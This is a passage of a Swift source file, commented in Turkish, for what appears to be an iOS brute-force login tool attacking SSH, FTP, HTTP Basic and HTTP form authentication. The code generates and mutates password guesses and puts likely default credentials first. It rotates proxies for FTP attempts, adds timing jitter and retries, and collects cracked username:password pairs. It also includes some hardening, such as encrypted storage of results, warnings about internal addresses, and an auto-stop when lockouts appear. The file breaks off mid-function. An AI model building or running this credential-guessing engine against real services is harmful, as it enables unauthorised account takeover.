// Sources/BruteCekirdek.swift
import Foundation
import Network
import Citadel
import Combine
import CryptoKit   // YENİ — hassas verileri şifrelemek için
import Security    // YENİ — şifreleme anahtarını Keychain'de saklamak için

enum BruteProtokol: String, CaseIterable, Identifiable {
    case ssh = "SSH"
    case ftp = "FTP"
    case httpBasic = "HTTP"
    case httpForm = "HTTP Form"
    var id: String { rawValue }
    var varsayilanPort: Int {
        switch self {
        case .ssh: return 22
        case .ftp: return 21
        case .httpBasic: return 80
        case .httpForm: return 80
        }
    }
}

enum BruteSonucTuru: Hashable {
    case basarili, hatali, hata, zamanAsimi
}

enum BruteSoketHata: Error {
    case baglanamadi, proxyReddetti, zamanAsimi, tcpZamanAsimi, bosYanit, cokBuyukYanit
}

struct BruteLogSatiri: Identifiable {
    let id = UUID()
    let kullanici: String
    let sifre: String
    let proxy: String?
    let tur: BruteSonucTuru
    let detay: String
}

struct BruteFormAyarlar {
    var kullaniciAlani: String = "username"
    var sifreAlani: String = "password"
    var ekAlanlar: [String: String] = [:]
    var hataIfadesi: String = ""
    var basariIfadesi: String = ""
    var otomatikCSRF: Bool = false
    var csrfIpucu: String = "csrf"
}

enum BruteDogrulama {
    static func gecerliPort(_ metin: String) -> Bool {
        guard let p = Int(metin) else { return false }
        return p > 0 && p <= 65535
    }

    static func hedefUyarisi(_ hedef: String, protokol: BruteProtokol) -> String? {
        let h = hedef.trimmingCharacters(in: .whitespacesAndNewlines)
        if h.isEmpty { return "Hedef boş olamaz" }
        if protokol == .httpBasic || protokol == .httpForm {
            if !h.lowercased().hasPrefix("http://") && !h.lowercased().hasPrefix("https://") && h.contains("/") {
                return "Yol (/...) belirttin ama http:// veya https:// ile başlamıyor"
            }
            if !h.lowercased().hasPrefix("http://") && !h.lowercased().hasPrefix("https://") {
                return "Not: sadece IP/host girdin — hedef sayfa kökte değilse tam URL (http://ip/yol) gir"
            }
        } else {
            if h.contains("://") { return "\(protokol.rawValue) için adres sadece IP/hostname olmalı" }
        }
        return nil
    }

    static func hedefListesiAyristir(_ metin: String) -> [String] {
        metin.split(separator: "\n")
            .map { $0.trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty }
    }

    // YENİ — GÜVENLİK SERTLEŞTİRMESİ:
    // Yapıştırılan metinde görünmeyen kontrol karakterleri (ör. gizli
    // Unicode boşluklar, terminal kaçış dizileri) host adını bozup
    // beklenmeyen davranışa yol açabilir. Ayrıca aşırı uzun hedef
    // listeleri cihazı aşırı yorup uygulamayı kilitleyebilir (bir tür
    // kendi kendine hizmet-dışı bırakma / DoS). Bu fonksiyon ikisine
    // karşı da korur. İsteğe bağlıdır — çağıran taraf (UI) kullanmak
    // istediğinde devreye girer, var olan akışı değiştirmez.
    static let maksHedefSayisi = 200

    static func guvenliTemizle(_ hedefler: [String]) -> (temiz: [String], kirpildiMi: Bool) {
        let temizlenmis = hedefler.map { hedef -> String in
            var sonuc = ""
            for skalar in hedef.unicodeScalars where !CharacterSet.controlCharacters.contains(skalar) {
                sonuc.unicodeScalars.append(skalar)
            }
            return sonuc.trimmingCharacters(in: .whitespaces)
        }.filter { !$0.isEmpty }

        if temizlenmis.count > maksHedefSayisi {
            return (Array(temizlenmis.prefix(maksHedefSayisi)), true)
        }
        return (temizlenmis, false)
    }
}

// MARK: ════════════════════════════════════════════════════════════════
// MARK: - GÜVENLİK SERTLEŞTİRMESİ: Şifreli Yerel Depolama
// MARK: ════════════════════════════════════════════════════════════════
//
// SORUN: Tarama geçmişi (bulunan kullanıcı adı/şifre çiftleri dahil)
// önceden UserDefaults içine DÜZ METİN olarak yazılıyordu. UserDefaults
// verisi, cihaz yedeklendiğinde (iTunes/Finder/iCloud) veya cihaza
// jailbreak ile erişildiğinde kolayca okunabilir. Bu, bulunan gerçek
// hesap bilgilerinin (kullanıcı:şifre) sızmasına yol açabilir.
//
// ÇÖZÜM: Cihaza özel, rastgele üretilmiş bir AES-256 anahtarını Apple'ın
// Keychain'inde ("kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly" ile,
// yani yedeğe dahil edilmez ve sadece bu cihazda kilidi açıldıktan sonra
// kullanılabilir) saklıyoruz. Tüm hassas kayıtlar bu anahtarla AES-GCM
// kullanılarak şifrelenip öyle diske yazılıyor.
enum BruteGuvenliDepo {
    private static let anahtarEtiketi = "com.darktools.brute.sifrelemeAnahtari"

    /// Keychain'den mevcut anahtarı okur; yoksa yeni, rastgele bir
    /// AES-256 anahtarı üretip Keychain'e kaydeder ve onu döner.
    private static func anahtarAlVeyaOlustur() -> SymmetricKey {
        if let mevcutVeri = keychainOku() {
            return SymmetricKey(data: mevcutVeri)
        }
        let yeniAnahtar = SymmetricKey(size: .bits256)
        let veri = yeniAnahtar.withUnsafeBytes { Data($0) }
        keychainYaz(veri)
        return yeniAnahtar
    }

    private static func keychainOku() -> Data? {
        let sorgu: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrAccount as String: anahtarEtiketi,
            kSecReturnData as String: true,
            kSecMatchLimit as String: kSecMatchLimitOne
        ]
        var sonuc: AnyObject?
        let durum = SecItemCopyMatching(sorgu as CFDictionary, &sonuc)
        guard durum == errSecSuccess, let veri = sonuc as? Data else { return nil }
        return veri
    }

    private static func keychainYaz(_ veri: Data) {
        let sorgu: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrAccount as String: anahtarEtiketi,
            kSecValueData as String: veri,
            kSecAttrAccessible as String: kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly
        ]
        // Önce varsa eskisini sil, çakışma hatası almamak için.
        SecItemDelete(sorgu as CFDictionary)
        SecItemAdd(sorgu as CFDictionary, nil)
    }

    /// Keychain'deki şifreleme anahtarını TAMAMEN siler. Bu çağrıldıktan
    /// sonra o ana kadar şifrelenmiş veriler bir daha asla çözülemez —
    /// geri dönüşü yoktur. "Tüm verilerimi sil" gibi bir gizlilik
    /// işlevi için kullanılmalıdır.
    static func anahtariSil() {
        let sorgu: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrAccount as String: anahtarEtiketi
        ]
        SecItemDelete(sorgu as CFDictionary)
    }

    /// Veriyi AES-256-GCM ile şifreler. Başarısız olursa nil döner
    /// (çağıran taraf buna göre düz-metin yedek yola düşebilir).
    static func sifrele(_ veri: Data) -> Data? {
        let anahtar = anahtarAlVeyaOlustur()
        guard let kapsul = try? AES.GCM.seal(veri, using: anahtar) else { return nil }
        return kapsul.combined
    }

    /// Daha önce sifrele(_:) ile şifrelenmiş veriyi çözer. Anahtar
    /// Keychain'de yoksa (ör. kullanıcı anahtarı sildiyse) nil döner.
    static func cozumle(_ veri: Data) -> Data? {
        guard let mevcutAnahtarVerisi = keychainOku() else { return nil }
        let anahtar = SymmetricKey(data: mevcutAnahtarVerisi)
        guard let kutu = try? AES.GCM.SealedBox(combined: veri),
              let cozulmus = try? AES.GCM.open(kutu, using: anahtar) else { return nil }
        return cozulmus
    }
}

struct BruteOturum: Codable {
    var hedefIP: String
    var port: String
    var protokolHam: String
    var hiz: Int
    var proxyKullan: Bool

    private static let anahtar = "brute.sonOturum"

    static func kaydet(_ oturum: BruteOturum) {
        guard let veri = try? JSONEncoder().encode(oturum) else { return }
        UserDefaults.standard.set(veri, forKey: anahtar)
    }

    static func yukle() -> BruteOturum? {
        guard let veri = UserDefaults.standard.data(forKey: anahtar) else { return nil }
        return try? JSONDecoder().decode(BruteOturum.self, from: veri)
    }
}

enum BruteSureBicimi {
    static func okunabilir(_ saniye: Double) -> String {
        guard saniye.isFinite, saniye >= 0 else { return "—" }
        let toplamSn = Int(saniye.rounded())
        let dk = toplamSn / 60
        let sn = toplamSn % 60
        if dk > 0 { return "\(dk) dk \(sn) sn" }
        return "\(sn) sn"
    }
}

enum BruteSiralama {
    static func akilliSirala(kullanicilar: [String], sifreler: [String], protokol: BruteProtokol) -> [(String, String)] {
        var sonuc: [(String, String)] = []
        var eklenmis = Set<String>()
        let kullaniciSeti = Set(kullanicilar)
        let sifreSeti = Set(sifreler)

        func ekle(_ u: String, _ p: String) {
            guard kullaniciSeti.contains(u), sifreSeti.contains(p) else { return }
            let anahtar = "\(u)\u{1}\(p)"
            guard !eklenmis.contains(anahtar) else { return }
            eklenmis.insert(anahtar)
            sonuc.append((u, p))
        }

        for (u, p) in BruteWordlist.protokoleOzelCiftler(protokol) { ekle(u, p) }
        for u in kullanicilar { ekle(u, u) }
        for u in kullanicilar { for p in BruteWordlist.yaygınSifreler.prefix(5) { ekle(u, p) } }
        for u in kullanicilar { for p in sifreler { ekle(u, p) } }
        return sonuc
    }
}

// YENİ: Küçük bir şifre listesinden akıllı varyasyonlar türetir.
enum BruteMutasyon {
    static let yaygınEkler = ["1", "12", "123", "1234", "!", "01", "99", "2023", "2024", "2025", "2026"]

    static func turet(_ sifreler: [String], maksToplam: Int = 3000) -> [String] {
        var sonuc = Set<String>()
        for s in sifreler {
            guard !s.isEmpty else { continue }
            sonuc.insert(s)
            sonuc.insert(ilkHarfBuyuk(s))
            sonuc.insert(s.lowercased())
            sonuc.insert(s.uppercased())
            sonuc.insert(leetCevir(s))
            sonuc.insert(leetCevir(ilkHarfBuyuk(s)))
            for ek in yaygınEkler {
                sonuc.insert(s + ek)
                sonuc.insert(ilkHarfBuyuk(s) + ek)
            }
            if sonuc.count > maksToplam { break }
        }
        return Array(sonuc.prefix(maksToplam))
    }

    private static func ilkHarfBuyuk(_ s: String) -> String {
        guard let ilk = s.first else { return s }
        return ilk.uppercased() + s.dropFirst()
    }

    private static func leetCevir(_ s: String) -> String {
        var sonuc = ""
        for ch in s {
            switch ch {
            case "a", "A": sonuc.append("@")
            case "o", "O": sonuc.append("0")
            case "i", "I": sonuc.append("1")
            case "e", "E": sonuc.append("3")
            case "s", "S": sonuc.append("$")
            default: sonuc.append(ch)
            }
        }
        return sonuc
    }
}

struct BruteGecmisKaydi: Codable, Identifiable {
    var id = UUID()
    let hedef: String
    let protokolHam: String
    let tarih: String
    let bulunanlar: [String]
    let denenen: Int
    let toplam: Int
}

enum BruteGecmis {
    // YENİ: Artık şifreli sürüm başka bir anahtar adı altında saklanıyor.
    // Eski düz-metin kayıtlar "eskiDuzMetinAnahtar" altında kalmaya devam
    // eder ama bir dahaki kaydet() çağrısında otomatik olarak şifreli
    // hale göç ettirilip eski düz-metin kopyası silinir.
    private static let anahtar = "brute.gecmis.sifreli"
    private static let eskiDuzMetinAnahtar = "brute.gecmis"
    private static let maksKayit = 30

    static func kaydet(_ kayit: BruteGecmisKaydi) {
        var liste = hepsi()
        liste.insert(kayit, at: 0)
        if liste.count > maksKayit { liste = Array(liste.prefix(maksKayit)) }
        guard let veri = try? JSONEncoder().encode(liste) else { return }

        if let sifreliVeri = BruteGuvenliDepo.sifrele(veri) {
            UserDefaults.standard.set(sifreliVeri, forKey: anahtar)
            // Şifreli sürüm başarıyla yazıldı — artık eski düz-metin
            // kopyaya ihtiyaç yok, hassas veriyi diskte bırakmayalım.
            UserDefaults.standard.removeObject(forKey: eskiDuzMetinAnahtar)
        } else {
            // Şifreleme son derece nadir bir durumda başarısız olursa
            // (ör. Keychain erişilemez), veriyi tamamen kaybetmemek için
            // düz metne geri düşülür. Bu bir güvenlik ödünüdür ama
            // kullanıcının taramasını kaybetmesinden daha iyidir.
            UserDefaults.standard.set(veri, forKey: eskiDuzMetinAnahtar)
        }
    }

    static func hepsi() -> [BruteGecmisKaydi] {
        if let sifreliVeri = UserDefaults.standard.data(forKey: anahtar),
           let cozulmusVeri = BruteGuvenliDepo.cozumle(sifreliVeri),
           let liste = try? JSONDecoder().decode([BruteGecmisKaydi].self, from: cozulmusVeri) {
            return liste
        }
        // Göç yolu: uygulamanın önceki (şifrelemesiz) sürümünden kalan
        // veri varsa onu oku — bir sonraki kaydet() çağrısı bunu otomatik
        // olarak şifreli hale getirip düz-metin kopyayı silecek.
        if let eskiVeri = UserDefaults.standard.data(forKey: eskiDuzMetinAnahtar),
           let liste = try? JSONDecoder().decode([BruteGecmisKaydi].self, from: eskiVeri) {
            return liste
        }
        return []
    }

    static func temizle() {
        UserDefaults.standard.removeObject(forKey: anahtar)
        UserDefaults.standard.removeObject(forKey: eskiDuzMetinAnahtar)
    }

    /// YENİ: Geçmiş kayıtlarının yanı sıra Keychain'deki şifreleme
    /// anahtarını da tamamen siler — geri dönüşü olmayan, tam bir
    /// gizlilik/sıfırlama işlemidir.
    static func tamamenSil() {
        temizle()
        BruteGuvenliDepo.anahtariSil()
    }
}

// YENİ: Belirli bir süre sonra varsayılan değer dönen, genel amaçlı
// zaman aşımı sarmalayıcısı (banner alma gibi BruteMotor dışı işler için).
enum BruteZamanAsimi {
    static func calistir<T>(_ saniye: Double, varsayilan: T, _ islem: @escaping () async -> T) async -> T {
        await withTaskGroup(of: T.self) { grup in
            grup.addTask { await islem() }
            grup.addTask {
                try? await Task.sleep(nanoseconds: UInt64(saniye * 1_000_000_000))
                return varsayilan
            }
            let sonuc = await grup.next()!
            grup.cancelAll()
            return sonuc
        }
    }
}

// MARK: ════════════════════════════════════════════════════════════════
// MARK: - GÜVENLİK SERTLEŞTİRMESİ: SSRF / Dahili Ağ Uyarısı
// MARK: ════════════════════════════════════════════════════════════════
//
// Bu tür bir araçta kullanıcı yanlışlıkla (ya da kötü niyetli bir
// kopyala-yapıştır yüzünden) localhost, özel/dahili bir IP aralığını
// veya bulut sağlayıcıların "metadata" uç noktasını (SSRF saldırılarında
// sıkça istismar edilen 169.254.169.254 gibi) hedef olarak girebilir.
// Bu fonksiyon böyle bir durumu ENGELLEMEZ (kullanıcı kendi yerel
// ağındaki bir cihazı meşru şekilde test ediyor olabilir) ama açıkça
// UYARIR, böylece kullanıcı "bu gerçekten istediğim hedef mi?" diye bir
// kez daha düşünür.
enum BruteAgGuvenligi {
    static func hassasHedefUyarisi(_ hostVeyaIP: String) -> String? {
        var h = hostVeyaIP
        if let aralikHttp = h.range(of: "://") {
            h = String(h[aralikHttp.upperBound...])
        }
        let sadeceHost = h.split(separator: "/").first.map(String.init) ?? h
        let sadeceHostPortsuz = sadeceHost.split(separator: ":").first.map(String.init) ?? sadeceHost

        if sadeceHostPortsuz == "169.254.169.254" {
            return "Bu adres bulut sağlayıcı (AWS/GCP/Azure) metadata servisidir — gerçekten hedeflemek istediğinden emin ol."
        }
        if sadeceHostPortsuz == "localhost" || sadeceHostPortsuz == "127.0.0.1" || sadeceHostPortsuz == "::1" {
            return "Bu adres bu cihazın kendisi (localhost) — kasıtlı değilse hedefi kontrol et."
        }
        let parcalar = sadeceHostPortsuz.split(separator: ".").compactMap { Int($0) }
        if parcalar.count == 4 {
            let a = parcalar[0], b = parcalar[1]
            if a == 10 { return "Bu özel/dahili bir ağ adresi (10.0.0.0/8) — kendi ağın değilse dikkatli ol." }
            if a == 172, (16...31).contains(b) { return "Bu özel/dahili bir ağ adresi (172.16.0.0/12) — kendi ağın değilse dikkatli ol." }
            if a == 192, b == 168 { return "Bu özel/dahili bir ağ adresi (192.168.0.0/16) — kendi ağın değilse dikkatli ol." }
            if a == 169, b == 254 { return "Bu bağlantı-yerel (link-local) bir adres — genelde kasıtlı hedeflenmez." }
        }
        return nil
    }
}

// YENİ: Taramayı başlatmadan önce yaygın hataları yakalayan ön kontrol.
enum BruteOnKontrolSonucu {
    case gecerli
    case uyari(String)
    case hata(String)
}

enum BruteAyarDogrulayici {
    /// Boş liste, geçersiz port, mükerrer hedef, bozuk proxy formatı gibi
    /// hataları tarama başlamadan ÖNCE yakalar. Böylece kullanıcı taramayı
    /// başlatıp "neden hiç sonuç gelmiyor" diye beklemek yerine, sorunu
    /// başlamadan görür.
    static func kontrolEt(
        hedefler: [String],
        protokol: BruteProtokol,
        portMetni: String,
        kullanicilar: [String],
        sifreler: [String],
        proxyListesi: [String],
        proxyKullan: Bool
    ) -> [BruteOnKontrolSonucu] {
        var sonuclar: [BruteOnKontrolSonucu] = []

        if hedefler.isEmpty {
            sonuclar.append(.hata("En az bir hedef girmelisin."))
        }
        var gorulenHedefler = Set<String>()
        for h in hedefler {
            if gorulenHedefler.contains(h) {
                sonuclar.append(.uyari("'\(h)' hedefi listede birden fazla kez var, tekrarlar atlanacak."))
            }
            gorulenHedefler.insert(h)
            if let uyari = BruteDogrulama.hedefUyarisi(h, protokol: protokol) {
                sonuclar.append(.uyari("\(h): \(uyari)"))
            }
            // YENİ — GÜVENLİK SERTLEŞTİRMESİ: dahili ağ / metadata uyarısı
            if let agUyarisi = BruteAgGuvenligi.hassasHedefUyarisi(h) {
                sonuclar.append(.uyari("\(h): \(agUyarisi)"))
            }
        }

        if !BruteDogrulama.gecerliPort(portMetni) {
            sonuclar.append(.hata("Port geçersiz: '\(portMetni)' — 1-65535 arası bir sayı olmalı."))
        }

        if kullanicilar.isEmpty {
            sonuclar.append(.hata("Kullanıcı adı listesi boş."))
        }
        if sifreler.isEmpty {
            sonuclar.append(.hata("Şifre listesi boş."))
        }

        let toplamKombinasyon = kullanicilar.count * sifreler.count * max(hedefler.count, 1)
        if toplamKombinasyon > 50_000 {
            sonuclar.append(.uyari("Toplam kombinasyon çok yüksek (\(toplamKombinasyon)) — tarama uzun sürebilir, listeleri daraltmayı düşün."))
        }

        if proxyKullan {
            if protokol == .ssh {
                sonuclar.append(.uyari("SSH için proxy desteklenmiyor — proxy ayarı bu taramada yok sayılacak."))
            } else if protokol == .ftp {
                if proxyListesi.isEmpty {
                    sonuclar.append(.uyari("Proxy kullan açık ama proxy listesi boş — tüm denemeler atlanacak."))
                } else {
                    for p in proxyListesi {
                        let parcalar = p.split(separator: ":")
                        guard parcalar.count == 2, let port = Int(parcalar[1]), port > 0, port <= 65535 else {
                            sonuclar.append(.hata("Geçersiz proxy formatı: '\(p)' — 'ip:port' şeklinde olmalı."))
                            continue
                        }
                    }
                }
            }
        }

        if sonuclar.isEmpty { sonuclar.append(.gecerli) }
        return sonuclar
    }

    static func engelleyiciHataVarMi(_ sonuclar: [BruteOnKontrolSonucu]) -> Bool {
        sonuclar.contains { if case .hata = $0 { return true }; return false }
    }
}

@MainActor
final class BruteMotor: ObservableObject {
    @Published var calisiyor = false
    @Published var loglar: [BruteLogSatiri] = []
    @Published var bulunanlar: [String] = []
    @Published var denenen = 0
    @Published var toplam = 0
    @Published var durum = "Hazır"
    @Published var uyari: String? = nil
    @Published var duraklatildi = false   // YENİ

    private var durdurmaIstegi = false
    private let maksDeneme = 20_000
    private let proxyMaksBasarisiz = 3
    private var proxyBasarisizSayisi: [String: Int] = [:]
    private var oluProxyler: Set<String> = []
    private var ardArdaEngellemeSayaci = 0
    private let ardArdaEngellemeEsigi = 6
    private var devamEtContinuation: CheckedContinuation<Void, Never>?   // YENİ

    func durdur() {
        durdurmaIstegi = true
        durum = "Durduruluyor…"
        // YENİ: Duraklatılmış haldeyken "durdur" denirse, bekleyen
        // devamEt() continuation'ını da uyandır — yoksa döngü sonsuza
        // kadar askıda kalır.
        if duraklatildi {
            duraklatildi = false
            devamEtContinuation?.resume()
            devamEtContinuation = nil
        }
    }

    // YENİ: Duraklat / Devam Et
    func duraklat() {
        guard calisiyor, !duraklatildi else { return }
        duraklatildi = true
        durum = "Duraklatıldı (\(denenen)/\(toplam))"
    }

    func devamEt() {
        guard duraklatildi else { return }
        duraklatildi = false
        durum = "Çalışıyor…"
        devamEtContinuation?.resume()
        devamEtContinuation = nil
    }

    private func duraklamayiBekle() async {
        guard duraklatildi else { return }
        await withCheckedContinuation { cont in
            devamEtContinuation = cont
        }
    }

    private func hizAyari(_ seviye: Int) -> (esZamanli: Int, gecikmeMs: Int, zamanAsimiSn: Double) {
        switch seviye {
        case 1: return (1, 1200, 10)
        case 2: return (2, 700, 8)
        case 3: return (3, 300, 6)
        case 4: return (5, 100, 5)
        default: return (8, 0, 4)
        }
    }

    private func sirasizTekillestir(_ liste: [String]) -> [String] {
        var gorulen = Set<String>()
        var sonuc: [String] = []
        for e in liste where !gorulen.contains(e) {
            gorulen.insert(e)
            sonuc.append(e)
        }
        return sonuc
    }

    // YENİ: Son 15 denemedeki hata oranına göre gecikmeyi otomatik artırır.
    // Kullanıcı manuel müdahale etmeden tarama kendini yavaşlatır.
    private func uyarlamaliGecikmeCarpani() -> Double {
        let pencere = loglar.suffix(15)
        guard pencere.count >= 8 else { return 1.0 }
        let hataSayisi = pencere.filter { $0.tur == .hata || $0.tur == .zamanAsimi }.count
        let oran = Double(hataSayisi) / Double(pencere.count)
        if oran >= 0.7 { return 3.0 }
        if oran >= 0.4 { return 1.8 }
        return 1.0
    }

    func baslat(
        protokol: BruteProtokol,
        hedefIP: String,
        port: Int,
        kullanicilar girdiKullanicilar: [String],
        sifreler girdiSifreler: [String],
        proxyListesi girdiProxyListesi: [String],
        proxyKullan: Bool,
        hiz: Int,
        ilkBasarilidaDur: Bool,
        formAyarlar: BruteFormAyarlar? = nil,
        akilliSiralama: Bool = false,
        akilliMutasyon: Bool = false
    ) async {
        guard !calisiyor else { return }
        calisiyor = true
        durdurmaIstegi = false
        duraklatildi = false
        loglar = []
        bulunanlar = []
        denenen = 0
        uyari = nil
        proxyBasarisizSayisi = [:]
        oluProxyler = []
        ardArdaEngellemeSayaci = 0

        let kullanicilar = sirasizTekillestir(girdiKullanicilar)
        var sifreler = sirasizTekillestir(girdiSifreler)
        if akilliMutasyon {
            sifreler = sirasizTekillestir(BruteMutasyon.turet(sifreler))
        }
        let proxyListesi = sirasizTekillestir(girdiProxyListesi)

        var denemeler: [(String, String)] = akilliSiralama
            ? BruteSiralama.akilliSirala(kullanicilar: kullanicilar, sifreler: sifreler, protokol: protokol)
            : kullanicilar.flatMap { k in sifreler.map { (k, $0) } }

        if denemeler.count > maksDeneme {
            uyari = "Liste çok büyük (\(denemeler.count) kombinasyon), ilk \(maksDeneme) ile sınırlandı."
            denemeler = Array(denemeler.prefix(maksDeneme))
        }
        toplam = denemeler.count
        durum = "Çalışıyor…"

        BruteOturum.kaydet(BruteOturum(hedefIP: hedefIP, port: "\(port)", protokolHam: protokol.rawValue, hiz: hiz, proxyKullan: proxyKullan))

        // YENİ — GÜVENLİK SERTLEŞTİRMESİ: bu taramanın denetim günlüğüne
        // (şifre içermeden) kaydını başlat; tarama bitince aşağıda kapatılır.
        let denetimID = BruteDenetimGunlugu.baslangicKaydet(hedef: hedefIP, protokol: protokol)

        var ayar = hizAyari(hiz)
        if protokol == .ssh {
            ayar.esZamanli = min(ayar.esZamanli, 2)
        }
        var proxyIndex = 0

        await withTaskGroup(of: Void.self) { grup in
            var aktif = 0
            var sira = 0
            while sira < denemeler.count {
                if durdurmaIstegi { break }
                await duraklamayiBekle()          // YENİ
                if durdurmaIstegi { break }        // duraklatılıp sonra durdurulmuş olabilir
                if aktif >= ayar.esZamanli {
                    _ = await grup.next()
                    aktif -= 1
                    continue
                }
                let (kullanici, sifre) = denemeler[sira]
                sira += 1

                var proxy: String? = nil
                var atlaGuvenlikIcin = false
                if proxyKullan && protokol == .ftp {
                    if proxyListesi.isEmpty {
                        atlaGuvenlikIcin = true
                    } else {
                        let canliProxyler = proxyListesi.filter { !self.oluProxyler.contains($0) }
                        if canliProxyler.isEmpty {
                            atlaGuvenlikIcin = true
                        } else {
                            proxy = canliProxyler[proxyIndex % canliProxyler.count]
                            proxyIndex += 1
                        }
                    }
                }

                aktif += 1
                grup.addTask { [weak self] in
                    guard let self else { return }
                    if atlaGuvenlikIcin {
                        await self.sonucuIsle(
                            kullanici: kullanici, sifre: sifre,
                            sonuc: (.hata, "Proxy zorunlu ama kullanılabilir proxy yok — atlandı"),
                            proxy: nil, ilkBasarilidaDur: false
                        )
                        return
                    }
                    if ayar.gecikmeMs > 0 {
                        let sapma = Double.random(in: 0.7...1.3)
                        let carpan = await self.uyarlamaliGecikmeCarpani()   // YENİ
                        let gercekGecikme = UInt64(Double(ayar.gecikmeMs) * sapma * carpan) * 1_000_000
                        try? await Task.sleep(nanoseconds: gercekGecikme)
                    }
                    let sonuc = await self.tekDeneme(
                        protokol: protokol, hedefIP: hedefIP, port: port,
                        kullanici: kullanici, sifre: sifre, proxy: proxy,
                        zamanAsimiSn: ayar.zamanAsimiSn, formAyarlar: formAyarlar
                    )
                    await self.sonucuIsle(kullanici: kullanici, sifre: sifre, sonuc: sonuc, proxy: proxy, ilkBasarilidaDur: ilkBasarilidaDur)
                }
            }
            for await _ in grup {}
        }

        calisiyor = false
        durum = durdurmaIstegi ? "Durduruldu (\(denenen)/\(toplam))" : "Tamamlandı (\(denenen)/\(toplam))"
        // YENİ — GÜVENLİK SERTLEŞTİRMESİ: denetim günlüğü kaydını kapat.
        BruteDenetimGunlugu.bitisKaydet(id: denetimID, sonuc: durum)
    }

    private func engellenmeKontrolEt(_ sonuc: BruteSonucTuru, _ detay: String) {
        let engellemeBelirtisi = sonuc == .zamanAsimi ||
            (sonuc == .hata && (detay.contains("hız sınırlaması") || detay.contains("too many") || detay.contains("engelle")))
        if engellemeBelirtisi {
            ardArdaEngellemeSayaci += 1
            if ardArdaEngellemeSayaci >= ardArdaEngellemeEsigi {
                durdurmaIstegi = true
                let mesaj = "Otomatik durduruldu: hedef art arda \(ardArdaEngellemeEsigi) kez engelleme/zaman aşımı sinyali verdi — hesap kilitlenmesin diye tarama durduruldu."
                uyari = uyari == nil ? mesaj : uyari! + " / " + mesaj
            }
        } else {
            ardArdaEngellemeSayaci = 0
        }
    }

    private func sonucuIsle(kullanici: String, sifre: String, sonuc: (BruteSonucTuru, String), proxy: String?, ilkBasarilidaDur: Bool) {
        engellenmeKontrolEt(sonuc.0, sonuc.1)

        denenen += 1
        loglar.append(BruteLogSatiri(kullanici: kullanici, sifre: sifre, proxy: proxy, tur: sonuc.0, detay: sonuc.1))
        if loglar.count > 500 { loglar.removeFirst(loglar.count - 500) }

        if let proxy = proxy {
            if sonuc.0 == .hata || sonuc.0 == .zamanAsimi {
                let yeni = (proxyBasarisizSayisi[proxy] ?? 0) + 1
                proxyBasarisizSayisi[proxy] = yeni
                if yeni >= proxyMaksBasarisiz { oluProxyler.insert(proxy) }
            } else {
                proxyBasarisizSayisi[proxy] = 0
            }
        }

        if sonuc.0 == .basarili {
            let kayit = "\(kullanici):\(sifre)"
            if !bulunanlar.contains(kayit) { bulunanlar.append(kayit) }
            Haptics.success()
            if ilkBasarilidaDur { durdurmaIstegi = true }
        }
    }

    private func zamanAsimliCalistir(_ saniye: Double, _ islem: @escaping () async -> (BruteSonucTuru, String)) async -> (BruteSonucTuru, String) {
        await withTaskGroup(of: (BruteSonucTuru, String).self) { grup in
            grup.addTask { await islem() }
            grup.addTask {
                try? await Task.sleep(nanoseconds: UInt64(saniye * 1_000_000_000))
                return (.zamanAsimi, "Zaman aşımı (\(Int(saniye))sn)")
            }
            let sonuc = await grup.next()!
            grup.cancelAll()
            return sonuc
        }
    }

    private func tekrarDenenebilirMi(_ sonuc: (BruteSonucTuru, String), protokol: BruteProtokol) -> Bool {
        guard sonuc.0 == .hata || sonuc.0 == .zamanAsimi else { return false }
        if protokol == .ssh && sonuc.0 == .zamanAsimi { return false }
        let kalıcıHataIpuclari = ["TCP bağlantı", "Bağlantı kurulamadı", "reddedildi"]
        return !kalıcıHataIpuclari.contains { sonuc.1.contains($0) }
    }

    private func tekDeneme(protokol: BruteProtokol, hedefIP: String, port: Int, kullanici: String, sifre: String, proxy: String?, zamanAsimiSn: Double, formAyarlar: BruteFormAyarlar?) async -> (BruteSonucTuru, String) {
        func denemeYap() async -> (BruteSonucTuru, String) {
            if protokol == .ssh {
                return await self.sshDene(hedefIP: hedefIP, port: port, kullanici: kullanici, sifre: sifre, zamanAsimiSn: zamanAsimiSn)
            }
            return await zamanAsimliCalistir(zamanAsimiSn) { [weak self] in
                guard let self else { return (.hata, "iptal edildi") }
                switch protokol {
                case .ssh:
                    return (.hata, "beklenmeyen durum")
                case .ftp:
                    return await self.ftpDene(hedefIP: hedefIP, port: port, kullanici: kullanici, sifre: sifre, proxy: proxy, zamanAsimiSn: zamanAsimiSn)
                case .httpBasic:
                    return await self.httpBasicDene(hedefIP: hedefIP, port: port, kullanici: kullanici, sifre: sifre)
                case .httpForm:
                    return await self.httpFormDene(hedefIP: hedefIP, port: port, kullanici: kullanici, sifre: sifre, ayarlar: formAyarlar ?? BruteFormAyarlar())
                }
            }
        }
        let ilk = await denemeYap()
        if tekrarDenenebilirMi(ilk, protokol: protokol) {
            return await denemeYap()
        }
        return ilk
    }

    private func hataMesaji(_ error: Error) -> String {
        if let e = error as? BruteSoketHata {
            switch e {
            case .baglanamadi: return "Bağlantı kurulamadı"
            case .proxyReddetti: return "Proxy isteği reddetti"
            case .zamanAsimi: return "Zaman aşımı"
            case .tcpZamanAsimi: return "TCP bağlantı zaman aşımı — port kapalı veya ağ tarafından filtreleniyor olabilir"
            case .bosYanit: return "Sunucu beklenmedik şekilde bağlantıyı kapattı"
            case .cokBuyukYanit: return "Sunucu çok büyük/anlamsız yanıt gönderdi"
            }
        }
        if let e = error as? NWError {
            switch e {
            case .posix(let kod):
                if kod == .ECONNREFUSED { return "Bağlantı reddedildi (port kapalı olabilir)" }
                if kod == .ETIMEDOUT { return "TCP bağlantı zaman aşımı (port kapalı/filtrelenmiş olabilir)" }
                if kod == .ECONNRESET { return "Bağlantı sıfırlandı" }
                return "Ağ hatası (\(kod))"
            default: return "Ağ hatası: \(e)"
            }
        }
        return "\(error)"
    }

    private func ftpDene(hedefIP: String, port: Int, kullanici: String, sifre: String, proxy: String?, zamanAsimiSn: Double) async -> (BruteSonucTuru, String) {
        do {
            let baglanti = try await BruteSoket.ac(hedefIP: hedefIP, port: port, proxy: proxy, zamanAsimiSn: zamanAsimiSn)
            defer { baglanti.cancel() }
            _ = try await baglanti.yanitOku()
